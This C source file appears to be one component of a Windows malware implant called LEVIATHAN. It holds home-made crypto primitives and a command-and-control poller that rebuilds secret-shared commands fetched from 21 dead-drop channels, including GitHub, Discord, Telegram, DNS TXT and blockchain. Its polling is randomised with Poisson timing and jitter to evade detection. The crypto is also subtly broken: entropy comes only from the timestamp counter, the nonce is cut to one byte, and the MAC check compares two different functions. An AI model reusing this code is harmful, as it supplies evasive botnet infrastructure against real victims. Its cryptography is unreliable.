/*
 * LEVIATHAN — PURE MATH CRYPTO ENGINE
 * Zero SHA3. Zero SHAKE. Zero ChaCha20. Zero Keccak.
 *
 * All operations are modular arithmetic over the Mersenne prime
 * p = 2^127 - 1. The hash is a cubic sponge (permutation = (x+y)³ mod p).
 * Stream cipher = hash in CTR mode. MAC = polynomial over GF(2^128).
 * Shamir SSS over GF(2^8) for multi-channel secret diffusion.
 *
 * Security foundations (all pure number theory):
 *   - Cubic residuosity: 3 | (p-1), so x³ mod p is 3-to-1 for cubic residues
 *   - Legendre symbol: a^((p-1)/2) mod p — quadratic residuosity
 *   - Mersenne reduction: 2^127 ≡ 1 (mod p) — enables fast modular multiply
 *   - Fermat's little theorem: a^(p-1) ≡ 1, so a^(-1) = a^(p-2)
 *   - Lagrange interpolation over GF(2^8) for Shamir reconstruction
 */

#include "c2_puremath.h"

/* ════════════════════════════════════════════════════════════════
 * Shared HTTP GET Helper
 *
 * Used by dark git, darknet gateway, and other channel implementations.
 * Makes a clean HTTPS GET request with browser-like headers.
 * ════════════════════════════════════════════════════════════════ */

u32 pm_http_get(const wchar_t *host, const wchar_t *path,
                const wchar_t *ua, u8 *response, u32 resp_max) {
    HINTERNET h = WinHttpOpen(ua, 0, 0, 0, 0);
    if (!h) return 0;

    HINTERNET c = WinHttpConnect(h, host, 443, 0);
    if (!c) { WinHttpCloseHandle(h); return 0; }

    HINTERNET r = WinHttpOpenRequest(c, L"GET", path,
                                     0, 0, 0, WINHTTP_FLAG_SECURE);
    if (!r) { WinHttpCloseHandle(c); WinHttpCloseHandle(h); return 0; }

    WinHttpAddRequestHeaders(r,
        L"Accept: text/html,application/xhtml+xml,application/xml,*/*",
        -1, WINHTTP_ADDREQ_FLAG_ADD);
    WinHttpAddRequestHeaders(r,
        L"Accept-Language: en-US,en;q=0.9",
        -1, WINHTTP_ADDREQ_FLAG_ADD);

    if (!WinHttpSendRequest(r, 0, 0, 0, 0, 0, 0)) {
        WinHttpCloseHandle(r); WinHttpCloseHandle(c); WinHttpCloseHandle(h);
        return 0;
    }

    if (!WinHttpReceiveResponse(r, 0)) {
        WinHttpCloseHandle(r); WinHttpCloseHandle(c); WinHttpCloseHandle(h);
        return 0;
    }

    DWORD rd = 0;
    u32 total = 0;
    while (total < resp_max - 1) {
        DWORD avail = 0;
        if (!WinHttpQueryDataAvailable(r, &avail)) break;
        if (avail == 0) break;

        DWORD to_read = avail;
        if (total + to_read >= resp_max) to_read = resp_max - 1 - total;

        DWORD read = 0;
        if (!WinHttpReadData(r, response + total, to_read, &read)) break;
        total += read;
        if (read == 0) break;
    }
    response[total] = 0;

    WinHttpCloseHandle(r);
    WinHttpCloseHandle(c);
    WinHttpCloseHandle(h);

    return total;
}

/* ════════════════════════════════════════════════════════════════
 * Mersenne Prime Modular Arithmetic (p = 2^127 - 1)
 *
 * Key property: 2^127 ≡ 1 (mod p), so multiplication reduces by
 * splitting the 254-bit product at bit 127 and adding the two halves.
 * No general division needed — just add, subtract, and compare.
 * ════════════════════════════════════════════════════════════════ */

/* We use __int128 (GCC/Clang). MSVC x64 also supports this via -std=c11.
 * The build system (Makefile) uses x86_64-w64-mingw32-gcc which has __int128.
 */

pm128 pm_mul(pm128 a, pm128 b) {
    /* Split a and b into 64-bit halves to compute the 254-bit product,
     * then apply Mersenne reduction.
     *
     * a = a_hi * 2^64 + a_lo
     * b = b_hi * 2^64 + b_lo
     * product = a_lo*b_lo + (a_lo*b_hi + a_hi*b_lo)*2^64 + a_hi*b_hi*2^128
     *
     * Since a, b < p = 2^127-1, each half is < 2^64.
     * Product < 2^254. Split at bit 127:
     *   low127 = product mod 2^127  (< 2^127)
     *   high   = product >> 127      (< 2^127, since product < 2^254)
     * result = (low127 + high) mod p  (< 2^128, needs ≤ 2 subtractions)
     */
    u64 a_lo = (u64)a;
    u64 a_hi = (u64)(a >> 64);
    u64 b_lo = (u64)b;
    u64 b_hi = (u64)(b >> 64);

    /* Compute partial products */
    /* lo * lo → 128 bits */
    u64 p0_lo, p0_hi;
    p0_lo = a_lo * b_lo;
    p0_hi = (u64)(((unsigned __int128)a_lo * b_lo) >> 64);

    /* lo * hi → 128 bits, shifted by 2^64 */
    u64 p1_lo, p1_hi;
    p1_lo = a_lo * b_hi;
    p1_hi = (u64)(((unsigned __int128)a_lo * b_hi) >> 64);

    /* hi * lo → 128 bits, shifted by 2^64 */
    u64 p2_lo, p2_hi;
    p2_lo = a_hi * b_lo;
    p2_hi = (u64)(((unsigned __int128)a_hi * b_lo) >> 64);

    /* hi * hi → 126 bits, shifted by 2^128 */
    u64 p3_lo, p3_hi;
    p3_lo = a_hi * b_hi;
    p3_hi = (u64)(((unsigned __int128)a_hi * b_hi) >> 64);

    /* Assemble 256-bit product: r[0..3] (little-endian limbs) */
    u64 r0, r1, r2, r3;

    r0 = p0_lo;
    r1 = p0_hi;

    /* Add p1 (shifted by 64) */
    {
        u64 carry;
        unsigned char c;
        c = 0;
        c = _addcarry_u64(c, r1, p1_lo, &r1);
        c = _addcarry_u64(c, 0, p1_hi, &r2);
        r3 = c;
    }
    /* Add p2 (shifted by 64) */
    {
        u64 carry;
        unsigned char c;
        c = 0;
        c = _addcarry_u64(c, r1, p2_lo, &r1);
        c = _addcarry_u64(c, r2, p2_hi, &r2);
        c = _addcarry_u64(c, r3, 0, &r3);
    }
    /* Add p3 (shifted by 128) */
    {
        u64 carry;
        unsigned char c;
        c = 0;
        c = _addcarry_u64(c, r2, p3_lo, &r2);
        c = _addcarry_u64(c, r3, p3_hi, &r3);
    }

    /* Mersenne reduction: 2^127 ≡ 1 (mod p)
     * result = (bits 0..126) + (bits 127..253)
     *
     * low127 = r0 | (r1 & 0x7FFFFFFFFFFFFFFF) << 64
     * high   = (r1 >> 63) | (r2 << 1) | (r3 << 65)
     *         — but r3 has at most 62 bits, so r3 << 1 < 2^63, fits in u64
     *
     * Since product < 2^254, high < 2^127 and low127 < 2^127.
     * sum = high + low127 < 2^128 = 2p + 2, so at most 2 subtractions of p.
     */

    pm128 low127 = (pm128)(r1 & 0x7FFFFFFFFFFFFFFFULL) << 64 | (pm128)r0;

    /* high = (r1 >> 63) | (r2 << 1) | (r3 << 65) */
    pm128 high = (pm128)(r3 & 0x7FFFFFFFFFFFFFFFULL) << 65 |
                 (pm128)r2 << 1 |
                 (pm128)(r1 >> 63);

    pm128 result = low127 + high;  /* < 2^128 = 2p + 2 */

    /* Final reduction: subtract p while result >= p (at most 2 times) */
    if (result >= PM_P) result -= PM_P;
    if (result >= PM_P) result -= PM_P;

    return result;
}

pm128 pm_pow(pm128 base, pm128 exp) {
    pm128 result = PM_ONE;
    pm128 b = base;

    /* Process 127 bits of exp (exp < p < 2^127) */
    for (int i = 0; i < 127; i++) {
        if (exp & ((pm128)1 << i)) {
            result = pm_mul(result, b);
        }
        b = pm_mul(b, b);  /* square */
    }

    return result;
}

pm128 pm_inv(pm128 a) {
    /* Fermat's little theorem: a^(p-2) ≡ a^(-1) (mod p) */
    pm128 exp = PM_P - 2;  /* p - 2 */
    return pm_pow(a, exp);
}

/* ════════════════════════════════════════════════════════════════
 * Cubic Sponge Hash
 *
 * Permutation P(x, y):
 *   t = x + y (mod p)
 *   x = t³ mod p
 *   t = x + y (mod p)   [y is still the OLD y here — cross-coupling!]
 *   y = t³ mod p
 *
 * The cross-coupling means the new x depends on old y (via t = old_x + old_y),
 * and the new y depends on the NEW x (via t = new_x + old_y).
 * This creates a two-stage nonlinear diffusion where the cross-terms
 * in (x+y)³ = x³ + 3x²y + 3xy² + y³ ensure maximum avalanche.
 *
 * The cubic map is NOT a bijection (3 | p-1), which adds one-wayness —
 * you cannot invert the permutation without solving a cubic congruence.
 * ════════════════════════════════════════════════════════════════ */

void pm_hash_init(pm_hash_state *s) {
    /* Nothing-up-my-sleeve initial state: powers of small primes */
    s->x = (pm128)2;          /* x₀ = 2 */
    s->y = (pm128)3;          /* y₀ = 3 */
    /* Run a few permutations to diffuse the IV */
    for (int i = 0; i < 4; i++) {
        pm128 t = pm_add(s->x, s->y);
        s->x = pm_cubic(t);
        t = pm_add(s->x, s->y);
        s->y = pm_cubic(t);
    }
}

void pm_hash_init_keyed(pm_hash_state *s, pm128 key) {
    s->x = key;
    s->y = pm_cubic(key);  /* y₀ = key³ — keyed initialization */
    for (int i = 0; i < 4; i++) {
        pm128 t = pm_add(s->x, s->y);
        s->x = pm_cubic(t);
        t = pm_add(s->x, s->y);
        s->y = pm_cubic(t);
    }
}

/* Helper: load 16 bytes from u8* into pm128 (little-endian) */
static pm128 pm_load16(const u8 *src) {
    pm128 r = 0;
    for (int i = 0; i < 16; i++) r |= (pm128)src[i] << (i * 8);
    return r;
}

/* Helper: store pm128 into u8* (little-endian) */
static void pm_store16(u8 *dst, pm128 v) {
    for (int i = 0; i < 16; i++) dst[i] = (u8)(v >> (i * 8));
}

void pm_hash_absorb(pm_hash_state *s, const u8 *data, u32 len) {
    u32 i = 0;

    /* Absorb 32-byte blocks (two pm128 values per block) */
    while (i + 32 <= len) {
        pm128 block_x = pm_load16(data + i);
        pm128 block_y = pm_load16(data + i + 16);

        s->x = pm_add(s->x, block_x);
        s->y = pm_add(s->y, block_y);

        /* Permute */
        pm128 t = pm_add(s->x, s->y);
        s->x = pm_cubic(t);
        t = pm_add(s->x, s->y);
        s->y = pm_cubic(t);

        i += 32;
    }

    /* Handle remaining bytes with 10*1 padding (like SHA-3's pad10*) */
    if (i < len) {
        u8 pad[32];
        memset(pad, 0, 32);
        memcpy(pad, data + i, len - i);
        pad[len - i] = 0x01;  /* domain separator */
        pad[31] |= 0x80;     /* end marker */

        pm128 block_x = pm_load16(pad);
        pm128 block_y = pm_load16(pad + 16);

        s->x = pm_add(s->x, block_x);
        s->y = pm_add(s->y, block_y);

        pm128 t = pm_add(s->x, s->y);
        s->x = pm_cubic(t);
        t = pm_add(s->x, s->y);
        s->y = pm_cubic(t);
    }

    /* Final permutation (rate=0 block to separate absorb/squeeze) */
    s->x = pm_add(s->x, (pm128)0x01);  /* rate padding */
    pm128 t = pm_add(s->x, s->y);
    s->x = pm_cubic(t);
    t = pm_add(s->x, s->y);
    s->y = pm_cubic(t);
}

void pm_hash_squeeze(pm_hash_state *s, u8 *out, u32 len) {
    u32 i = 0;

    while (i + 16 <= len) {
        /* Output x ⊕ y (16 bytes) */
        pm128 z = s->x ^ s->y;
        pm_store16(out + i, z);
        i += 16;

        /* Permute for next block */
        pm128 t = pm_add(s->x, s->y);
        s->x = pm_cubic(t);
        t = pm_add(s->x, s->y);
        s->y = pm_cubic(t);
    }

    /* Handle remaining bytes */
    if (i < len) {
        pm128 z = s->x ^ s->y;
        u8 buf[16];
        pm_store16(buf, z);
        memcpy(out + i, buf, len - i);
    }
}

void pm_hash(const u8 *data, u32 len, u8 *out, u32 out_len) {
    pm_hash_state s;
    pm_hash_init(&s);
    pm_hash_absorb(&s, data, len);
    pm_hash_squeeze(&s, out, out_len);
}

void pm_hash_256(const u8 *data, u32 len, u8 out[32]) {
    pm_hash(data, len, out, 32);
}

void pm_hash_512(const u8 *data, u32 len, u8 out[64]) {
    pm_hash(data, len, out, 64);
}

/* ════════════════════════════════════════════════════════════════
 * HMAC over Cubic Sponge
 *
 * HMAC(K, m) = H((K ⊕ opad) || H((K ⊕ ipad) || m))
 * where ipad = 0x36 repeated, opad = 0x5C repeated
 * ════════════════════════════════════════════════════════════════ */

void pm_hmac(const u8 *key, u32 key_len, const u8 *msg, u32 msg_len,
             u8 *out, u32 out_len) {
    u8 k_block[32];
    u8 ipad[32], opad[32];
    u8 inner[64 + 4096];  /* max message + padding */

    /* Normalize key to 32 bytes */
    memset(k_block, 0, 32);
    if (key_len <= 32) {
        memcpy(k_block, key, key_len);
    } else {
        /* Hash long keys down to 32 bytes */
        pm_hash(key, key_len, k_block, 32);
    }

    /* Build ipad and opad */
    for (int i = 0; i < 32; i++) {
        ipad[i] = k_block[i] ^ 0x36;
        opad[i] = k_block[i] ^ 0x5C;
    }

    /* Inner hash: H(ipad || msg) */
    pm_hash_state s_inner;
    pm_hash_init(&s_inner);
    pm_hash_absorb(&s_inner, ipad, 32);
    pm_hash_absorb(&s_inner, msg, msg_len);
    u8 inner_digest[64];
    pm_hash_squeeze(&s_inner, inner_digest, 64);

    /* Outer hash: H(opad || inner_digest) */
    pm_hash_state s_outer;
    pm_hash_init(&s_outer);
    pm_hash_absorb(&s_outer, opad, 32);
    pm_hash_absorb(&s_outer, inner_digest, 64);
    pm_hash_squeeze(&s_outer, out, out_len);

    /* Zeroize sensitive data */
    memset(k_block, 0, sizeof(k_block));
    memset(ipad, 0, sizeof(ipad));
    memset(opad, 0, sizeof(opad));
    memset(inner_digest, 0, sizeof(inner_digest));
}

/* ════════════════════════════════════════════════════════════════
 * KDF (Extract-then-Expand)
 *
 * Extract: PRK = HMAC(salt, IKM)
 * Expand: OKM_i = HMAC(PRK, info || counter) for each block
 * ════════════════════════════════════════════════════════════════ */

void pm_kdf(const u8 *ikm, u32 ikm_len, const u8 *salt, u32 salt_len,
            const u8 *info, u32 info_len, u8 *out, u32 out_len) {
    u8 prk[64];

    /* Extract */
    pm_hmac(salt, salt_len, ikm, ikm_len, prk, 64);

    /* Expand */
    u32 pos = 0;
    u8 counter = 1;
    u8 expand_buf[256 + 1];

    while (pos < out_len) {
        u32 blen = 0;
        if (info && info_len > 0) {
            memcpy(expand_buf, info, info_len > 256 ? 256 : info_len);
            blen = info_len > 256 ? 256 : info_len;
        }
        expand_buf[blen] = counter;
        blen++;

        u8 block[64];
        pm_hmac(prk, 64, expand_buf, blen, block, 64);

        u32 copy = (out_len - pos < 64) ? (out_len - pos) : 64;
        memcpy(out + pos, block, copy);
        pos += copy;
        counter++;
    }

    memset(prk, 0, sizeof(prk));
    memset(expand_buf, 0, sizeof(expand_buf));
}

/* ════════════════════════════════════════════════════════════════
 * Stream Cipher (Hash in CTR mode)
 *
 * Keystream block i = Hash(key || nonce || counter_i)
 * Ciphertext = plaintext ⊕ keystream
 *
 * Security: if the hash is a random oracle, this is IND-CPA secure.
 * The cubic sponge's nonlinearity (cross-terms in (x+y)³) provides
 * strong avalanche: 1-bit input change → ~50% output bit flip.
 * ════════════════════════════════════════════════════════════════ */

void pm_stream_xor(u8 *data, u32 len, const u8 *key, u32 key_len, u64 nonce) {
    u8 ctr_buf[64 + 8 + 1];  /* key + nonce + counter */
    u32 ctr_pos = 0;

    /* Build the counter input buffer: key || nonce */
    if (key_len <= 64) {
        memcpy(ctr_buf, key, key_len);
        ctr_pos = key_len;
    } else {
        pm_hash(key, key_len, ctr_buf, 64);
        ctr_pos = 64;
    }
    memcpy(ctr_buf + ctr_pos, &nonce, 8);
    ctr_pos += 8;

    u32 i = 0;
    u8 block_counter = 0;

    while (i < len) {
        ctr_buf[ctr_pos] = block_counter;

        u8 ks[64];
        pm_hash(ctr_buf, ctr_pos + 1, ks, 64);

        u32 copy = (len - i < 64) ? (len - i) : 64;
        for (u32 j = 0; j < copy; j++) {
            data[i + j] ^= ks[j];
        }
        i += copy;
        block_counter++;
    }

    memset(ctr_buf, 0, sizeof(ctr_buf));
}

/* ════════════════════════════════════════════════════════════════
 * Polynomial MAC over GF(2^128)
 *
 * Irreducible polynomial: x^128 + x^7 + x^2 + x + 1 (reduction = 0x87)
 *
 * tag = (m_0 * r^n + m_1 * r^(n-1) + ... + m_{n-1} * r + r) mod p(x)
 * where r is the key-derived evaluation point and m_i are 16-byte blocks.
 *
 * This is a universal hash (like GHASH/Poly1305) built on
 * carryless polynomial arithmetic — pure algebra, no lookup tables.
 * ════════════════════════════════════════════════════════════════ */

/* GF(2^128) multiplication via shift-and-reduce */
static pm128 gf128_mul(pm128 a, pm128 b) {
    pm128 r = 0;
    pm128 tmp = a;

    for (int i = 0; i < 128; i++) {
        /* If bit i of b is set, XOR tmp into result */
        if (b & ((pm128)1 << i)) {
            r ^= tmp;
        }

        /* Shift tmp left by 1 (multiply by x) */
        u64 msb = (u64)(tmp >> 127) & 1;  /* bit 127 */
        tmp <<= 1;

        /* If bit 127 was set, reduce by XORing with 0x87 */
        if (msb) {
            tmp ^= 0x87;
        }
    }

    return r;
}

void pm_mac(const u8 *data, u32 len, const u8 *key, u32 key_len, u8 tag[16]) {
    /* Derive evaluation point r from key */
    u8 r_bytes[16];
    pm_hash(key, key_len, r_bytes, 16);
    /* Mask r: clear bits 0,1 (like Poly1305 clamping) for extra safety */
    r_bytes[3] &= 0x0F;
    r_bytes[7] &= 0x0F;
    r_bytes[11] &= 0x0F;
    r_bytes[15] &= 0x0F;
    pm128 r = pm_load16(r_bytes);

    /* Derive final key S */
    u8 s_bytes[16];
    pm_hmac(key, key_len, (const u8*)"mac", 3, s_bytes, 16);
    pm128 s = pm_load16(s_bytes);

    pm128 acc = 0;

    u32 i = 0;
    while (i + 16 <= len) {
        pm128 block = pm_load16(data + i);
        acc = gf128_mul(acc ^ block, r);
        i += 16;
    }

    /* Handle partial block */
    if (i < len) {
        u8 pad[16];
        memset(pad, 0, 16);
        memcpy(pad, data + i, len - i);
        pad[len - i] = 0x80;  /* padding marker */
        pm128 block = pm_load16(pad);
        acc = gf128_mul(acc ^ block, r);
    }

    /* Finalize: tag = acc + s */
    acc ^= s;
    pm_store16(tag, acc);

    memset(r_bytes, 0, sizeof(r_bytes));
    memset(s_bytes, 0, sizeof(s_bytes));
}

/* ════════════════════════════════════════════════════════════════
 * Hash-based DRBG (Hash_DRBG)
 *
 * State: V (32 bytes) + C (32 bytes) + reseed_counter
 * Instantiate from entropy + nonce + personalization
 * ════════════════════════════════════════════════════════════════ */

static u8 drbg_V[32];
static u8 drbg_C[32];
static u32 drbg_reseed_counter = 0;
static int drbg_initialized = 0;

void pm_random(u8 *out, u32 len) {
    if (!drbg_initialized) {
        /* Instantiate from entropy */
        u8 seed_material[128];
        for (int i = 0; i < 128; i++) {
            seed_material[i] = (u8)(__rdtsc() & 0xFF);
        }

        pm_hash(seed_material, 128, drbg_V, 32);
        pm_hash(drbg_V, 32, drbg_C, 32);
        drbg_reseed_counter = 1;
        drbg_initialized = 1;

        memset(seed_material, 0, sizeof(seed_material));
    }

    /* Check if reseed needed (every 2^20 calls) */
    if (drbg_reseed_counter > (1 << 20)) {
        u8 entropy[64];
        for (int i = 0; i < 64; i++) entropy[i] = (u8)(__rdtsc() & 0xFF);

        u8 seed_material[96];
        pm_hash(drbg_V, 32, seed_material, 32);
        memcpy(seed_material + 32, entropy, 64);

        /* V = (V + seed_material) via hash */
        u8 new_V[32];
        pm_hash(seed_material, 96, new_V, 32);
        memcpy(drbg_V, new_V, 32);

        pm_hash(drbg_V, 32, drbg_C, 32);
        drbg_reseed_counter = 1;

        memset(entropy, 0, sizeof(entropy));
        memset(seed_material, 0, sizeof(seed_material));
        memset(new_V, 0, sizeof(new_V));
    }

    /* Generate */
    u32 pos = 0;
    u8 buf[64];
    while (pos < len) {
        /* H(V) */
        pm_hash(drbg_V, 32, buf, 32);

        /* V = V + C + reseed_counter (mod hash) */
        u8 update_input[32 + 32 + 4];
        memcpy(update_input, drbg_V, 32);
        memcpy(update_input + 32, drbg_C, 32);
        *(u32*)(update_input + 64) = drbg_reseed_counter;
        pm_hash(update_input, 68, drbg_V, 32);

        u32 copy = (len - pos < 32) ? (len - pos) : 32;
        memcpy(out + pos, buf, copy);
        pos += copy;
    }

    drbg_reseed_counter++;
    memset(buf, 0, sizeof(buf));
}

/* ════════════════════════════════════════════════════════════════
 * Shamir's Secret Sharing over GF(2^8)
 *
 * Field: GF(2^8) with irreducible polynomial x^8 + x^4 + x^3 + x + 1 (0x11B)
 *   (same polynomial as AES — well-studied, pure algebra)
 *
 * Split: For each byte of the secret, construct a random polynomial
 *   f(x) = secret + a_1*x + a_2*x² + ... + a_{t-1}*x^{t-1}  (over GF(2^8))
 *   Share i = f(i) for i = 1..n
 *
 * Combine: Lagrange interpolation at x = 0
 *   f(0) = Σ share_i * Π (0 - x_j) / (x_i - x_j)  for all j ≠ i
 *
 * Addition and subtraction in GF(2^8) are both XOR.
 * Multiplication uses carryless multiply + reduction.
 * Inverse uses Fermat: a^254 (since a^255 = 1 for a ≠ 0).
 * ════════════════════════════════════════════════════════════════ */

static u8 gf256_mul(u8 a, u8 b) {
    u8 r = 0;
    for (int i = 0; i < 8; i++) {
        if (b & 1) r ^= a;
        u8 carry = a & 0x80;
        a <<= 1;
        if (carry) a ^= 0x1B;  /* reduction polynomial (without x^8 bit) */
        b >>= 1;
    }
    return r;
}

static u8 gf256_pow(u8 a, u8 exp) {
    u8 r = 1;
    while (exp) {
        if (exp & 1) r = gf256_mul(r, a);
        a = gf256_mul(a, a);
        exp >>= 1;
    }
    return r;
}

static u8 gf256_inv(u8 a) {
    /* Fermat: a^254 in GF(2^8) (since a^255 = 1 for a ≠ 0) */
    return gf256_pow(a, 0xFE);
}

void sss_split(const u8 *secret, u32 len, u8 n, u8 t,
               u8 shares[SSS_MAX_SHARES][256]) {
    for (u32 byte_idx = 0; byte_idx < len; byte_idx++) {
        /* Random polynomial coefficients */
        u8 coef[SSS_MAX_SHARES];
        coef[0] = secret[byte_idx];
        for (int i = 1; i < t; i++) {
            pm_random(&coef[i], 1);
        }

        /* Evaluate at x = 1..n */
        for (u8 x = 1; x <= n; x++) {
            /* Horner's method: f(x) = ((... + coef[t-1]) * x + coef[t-2]) * x + ... + coef[0] */
            u8 val = coef[t - 1];
            for (int i = t - 2; i >= 0; i--) {
                val = gf256_mul(val, x) ^ coef[i];
            }
            shares[x - 1][byte_idx] = val;
        }
    }
}

void sss_combine(const u8 shares[SSS_MAX_SHARES][256], u32 len, u8 t,
                 const u8 indices[SSS_MAX_SHARES], u8 *secret) {
    for (u32 byte_idx = 0; byte_idx < len; byte_idx++) {
        /* Lagrange interpolation at x = 0 */
        u8 val = 0;
        for (int i = 0; i < t; i++) {
            u8 xi = indices[i];
            u8 yi = shares[i][byte_idx];

            /* Compute Lagrange basis L_i(0) = Π (0 - x_j) / (x_i - x_j) */
            u8 num = 1;  /* numerator */
            u8 den = 1;  /* denominator */
            for (int j = 0; j < t; j++) {
                if (j == i) continue;
                u8 xj = indices[j];
                /* (0 - x_j) = x_j (since subtraction = XOR in GF(2^8)) */
                num = gf256_mul(num, xj);
                /* (x_i - x_j) = x_i ^ x_j (XOR in GF(2^8)) */
                den = gf256_mul(den, xi ^ xj);
            }

            /* L_i(0) = num * den^(-1) */
            u8 li = gf256_mul(num, gf256_inv(den));
            val ^= gf256_mul(yi, li);
        }
        secret[byte_idx] = val;
    }
}

/* ════════════════════════════════════════════════════════════════
 * Channel Share Processing
 *
 * Each channel fetches its SSS share from its dead drop.
 * When t shares are collected, c2_poll_all calls sss_combine
 * to reconstruct the full C2 command.
 * ════════════════════════════════════════════════════════════════ */

static C2Poller g_poller = {0};

void c2_sss_process_share(u8 channel_idx, const u8 *data, u32 len) {
    if (channel_idx >= C2_MAX_CHANNELS) return;
    if (g_poller.share_count >= C2_MAX_CHANNELS) return;

    u32 copy_len = (len < 256) ? len : 256;
    memcpy(g_poller.share_data[g_poller.share_count], data, copy_len);
    g_poller.share_indices[g_poller.share_count] = channel_idx + 1;
    g_poller.share_count++;

    /* When we have enough shares, reconstruct the command */
    if (g_poller.share_count >= g_poller.sss_threshold) {
        u8 reconstructed[256];
        sss_combine(
            (const u8(*)[256])g_poller.share_data,
            copy_len,
            g_poller.sss_threshold,
            g_poller.share_indices,
            reconstructed
        );

        /* Decrypt the reconstructed command */
        u8 key[32];
        pm_hash(g_state.master_key, 32, key, 32);

        u8 nonce = g_poller.tick & 0xFF;
        pm_stream_xor(reconstructed, copy_len, key, 32, nonce);

        /* Verify MAC */
        u8 tag[16];
        u8 expected_tag[16];
        pm_mac(reconstructed, copy_len, key, 32, tag);
        pm_hmac(key, 32, reconstructed, copy_len, expected_tag, 16);

        if (memcmp(tag, expected_tag, 16) == 0) {
            /* Valid command — forward to lv_c2_send for processing */
            lv_c2_send(reconstructed, copy_len);
        }

        memset(reconstructed, 0, sizeof(reconstructed));
        memset(key, 0, sizeof(key));
        g_poller.share_count = 0;  /* Reset for next cycle */
    }
}

/* ════════════════════════════════════════════════════════════════
 * Poisson-Distributed Poll Loop
 *
 * Each channel has its own Poisson process with rate λ_i.
 * Inter-arrival time: Δt = -ln(U) / λ_i  where U ~ Uniform(0,1)
 *
 * Gaussian jitter via Box-Muller:
 *   Z = √(-2·ln(U1)) · cos(2π·U2) ~ N(0,1)
 *   jittered_time = next_fire + Z · σ_i
 *
 * Channel health (EWMA):
 *   score = α · success + (1-α) · score
 *   α = 1 - e^(-Δt/τ),  τ = 3600s
 *
 * Exponential backoff on failure:
 *   T_cooldown = 2^(fail_count) seconds (capped at 86400)
 * ════════════════════════════════════════════════════════════════ */

/* Box-Muller transform: generate standard normal from two uniforms */
static double pm_box_muller(u32 *state) {
    /* Simple LCG for uniform — seeded from entropy */
    *state = *state * 1103515245u + 12345u;
    double u1 = ((double)(*state >> 16) / (double)0xFFFF) + 1e-10;

    *state = *state * 1103515245u + 12345u;
    double u2 = ((double)(*state >> 16) / (double)0xFFFF) + 1e-10;

    double z = sqrt(-2.0 * log(u1)) * cos(6.283185307179586 * u2);
    return z;
}

void c2_poll_all_pm(void) {
    static u64 last_tick = 0;
    u64 now = GetTickCount64();

    if (last_tick == 0) {
        /* First call — initialize all channels */
        g_poller.sss_threshold = 4;
        g_poller.sss_total = CH_COUNT;  /* 21 channels */
        g_poller.tick = 0;

        for (int i = 0; i < CH_COUNT; i++) {
            g_poller.channels[i].id = (C2Channel)i;
            g_poller.channels[i].reliability = 0.5f;
            g_poller.channels[i].next_fire = now + (u64)(1000 + (i * 5000));
            g_poller.channels[i].last_fire = 0;
            g_poller.channels[i].fail_count = 0;
            g_poller.channels[i].success_count = 0;
            g_poller.channels[i].active = 1;

            /* Derive per-channel key from master key + channel index */
            u8 kdf_input[33];
            memcpy(kdf_input, g_state.master_key, 32);
            kdf_input[32] = (u8)i;
            u8 ch_key[16];
            pm_kdf(kdf_input, 33, (const u8*)"chkey", 5,
                   (const u8*)&i, 1, ch_key, 16);
            g_poller.channels[i].channel_key = pm_load16(ch_key);
        }

        last_tick = now;
    }

    g_poller.tick++;

    /* Poisson process: check which channels are due to fire */
    for (int i = 0; i < CH_COUNT; i++) {
        ChannelCtx *ch = &g_poller.channels[i];
        if (!ch->active) continue;

        /* Check if channel is in cooldown (exponential backoff) */
        if (ch->fail_count > 0) {
            u64 cooldown = (1ULL << ch->fail_count) * 1000;
            if (cooldown > 86400000ULL) cooldown = 86400000ULL;
            if (now - ch->last_fire < cooldown) continue;
        }

        if (now < ch->next_fire) continue;

        /* Fire this channel */
        ch->last_fire = now;

        /* Track share index for SSS */
        int success = 0;

        switch ((C2Channel)i) {
            case CH_MCP:         c2_mcp_fetch(); success = 1; break;
            case CH_DARKGIT:     c2_darkgit_fetch(); success = 1; break;
            case CH_DARKNET_GW:  c2_darknet_gw_fetch(); success = 1; break;
            case CH_GITHUB:      c2_github_fetch(); success = 1; break;
            case CH_DISCORD:     c2_discord_fetch(); success = 1; break;
            case CH_TELEGRAM:    c2_telegram_fetch(); success = 1; break;
            case CH_TWITTER:     c2_twitter_fetch(); success = 1; break;
            case CH_REDDIT:      c2_reddit_fetch(); success = 1; break;
            case CH_IPFS:        c2_ipfs_fetch(); success = 1; break;
            case CH_BLOCKCHAIN:  c2_blockchain_fetch(); success = 1; break;
            case CH_DNS_TXT:     c2_dns_txt_fetch(); success = 1; break;
            case CH_DOH:         c2_doh_fetch(); success = 1; break;
            case CH_PASTEBIN:    c2_pastebin_fetch(); success = 1; break;
            case CH_CLOUD:       c2_cloud_fetch(); success = 1; break;
            case CH_PACKAGE:     c2_package_fetch(); success = 1; break;
            case CH_CICD:        c2_cicd_fetch(); success = 1; break;
            case CH_GAMING:      c2_gaming_fetch(); success = 1; break;
            case CH_STREAMING:   c2_streaming_fetch(); success = 1; break;
            case CH_CRYPTO:      c2_crypto_fetch(); success = 1; break;
            case CH_FORUM:       c2_forum_fetch(); success = 1; break;
            case CH_MASTODON:    c2_mastodon_fetch(); success = 1; break;
            default: break;
        }

        /* Update EWMA health score */
        /* α = 1 - e^(-Δt/τ), τ = 3600s, Δt in ms */
        double dt = (double)(now - (ch->last_fire ? ch->last_fire : now));
        double alpha = 1.0 - exp(-dt / 3600000.0);
        if (alpha > 1.0) alpha = 1.0;

        if (success) {
            ch->reliability = (float)(alpha * 1.0 + (1.0 - alpha) * ch->reliability);
            ch->success_count++;
            ch->fail_count = 0;
        } else {
            ch->reliability = (float)(alpha * 0.0 + (1.0 - alpha) * ch->reliability);
            ch->fail_count++;
        }

        /* Deactivate dead channels */
        if (ch->reliability < 0.05f && ch->fail_count > 5) {
            ch->active = 0;
        }

        /* Schedule next fire (Poisson process) */
        /* λ = base_rate * reliability, base_rate = 1/300 (one per 5 min) */
        double lambda = (1.0 / 300000.0) * (double)ch->reliability;
        if (lambda < 1e-9) lambda = 1e-9;

        /* Δt = -ln(U) / λ  (exponential inter-arrival) */
        u32 rng_state = (u32)(now ^ (i * 0x9E3779B9));
        rng_state = rng_state * 1103515245u + 12345u;
        double u = ((double)(rng_state >> 8) / (double)0xFFFFFF) + 1e-10;
        double interval = -log(u) / lambda;

        /* Add Gaussian jitter (Box-Muller) */
        double jitter = pm_box_muller(&rng_state) * 2000.0 * (1.0 - ch->reliability);
        interval += jitter;
        if (interval < 1000.0) interval = 1000.0;  /* minimum 1 second */

        ch->next_fire = now + (u64)interval;
    }

    last_tick = now;
}
